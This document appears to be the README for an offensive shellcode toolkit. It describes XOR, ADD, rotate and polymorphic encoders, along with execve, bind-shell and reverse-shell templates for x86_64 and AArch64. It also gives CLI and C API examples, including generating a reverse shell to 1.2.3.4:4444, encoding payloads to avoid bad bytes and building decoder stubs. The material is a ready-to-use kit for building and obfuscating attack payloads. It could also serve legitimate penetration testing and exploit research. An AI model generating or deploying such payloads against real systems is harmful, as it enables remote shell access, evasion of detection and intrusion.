# Shellcode Kit

Encode, decode, generate shellcode with multiple encoders and templates.

## Encoders

| Encoder | Description |
|---------|-------------|
| XOR | Byte-wise XOR with key |
| ADD | Byte-wise ADD with key |
| ROL | Rotate left by key bits |
| ROR | Rotate right by key bits |
| POLY | 4-layer polymorphic (random encoder per layer) |

## Templates

| Template | Arch | Description |
|----------|------|-------------|
| execve | x86_64, AArch64 | Execute `/bin/sh` |
| bind | x86_64, AArch64 | Bind shell on port |
| reverse | x86_64, AArch64 | Reverse shell to IP:port |

## CLI

```bash
# Generate
aio shellcode --generate --template execve --arch x86_64 -o sc.bin
aio shellcode --generate --template bind --arch x86_64 --port 4444 -o bind.bin
aio shellcode --generate --template reverse --arch x86_64 --ip 1.2.3.4 --port 4444 -o rev.bin

# Encode
aio shellcode --encode --encoder xor --key 0 --bad-bytes 00,0a,0d -i sc.bin -o enc.bin
aio shellcode --encode --encoder poly --bad-bytes 00,0a,0d -i sc.bin -o poly.bin

# Decode
aio shellcode --decode --encoder xor --key 0x42 -i enc.bin -o dec.bin

# Polymorphic (4 random layers)
aio shellcode --polymorphic --bad-bytes 00,0a,0d -i sc.bin -o poly.bin

# Decoder stub
aio shellcode --decoder-stub --arch x86_64 --encoder xor --key 0x42 -o decoder.bin

# Find key avoiding bad bytes
aio shellcode --find-key --encoder xor --bad-bytes 00,0a,0d -i sc.bin
```

## API

```c
#include <aio/shellcode.h>

// Generate template
aio_sc_template_config_t cfg = {
    .arch = AIO_ARCH_X86_64,
    .type = AIO_SC_TEMPLATE_EXECVE,
    .cmd = "/bin/sh"
};
size_t len;
aio_sc_template_generate(&cfg, NULL, &len);
uint8_t *buf = malloc(len);
aio_sc_template_generate(&cfg, buf, &len);

// Encode
aio_sc_encoder_ctx_t enc = {
    .data = buf, .len = len,
    .key = 0x42, .type = AIO_SC_ENC_XOR
};
aio_sc_encode(&enc);

// Decode
aio_sc_decode(&enc);

// Find key
uint8_t key;
aio_sc_find_key(buf, len, AIO_SC_ENC_XOR, bad_bytes, 3, &key);

// Decoder stub
size_t stub_len;
aio_sc_decoder_stub(AIO_ARCH_X86_64, AIO_SC_ENC_XOR, 0x42, NULL, &stub_len);
uint8_t *stub = malloc(stub_len);
aio_sc_decoder_stub(AIO_ARCH_X86_64, AIO_SC_ENC_XOR, 0x42, stub, &stub_len);

// Polymorphic
aio_sc_polymorphic(buf, len, bad_bytes, 3, &out, &out_len);
```

## Bad Bytes

Default: `0x00, 0x0a, 0x0d` (null, newline, carriage return)

## Link

```cmake
target_link_libraries(your_target PRIVATE aio-shellcode)
```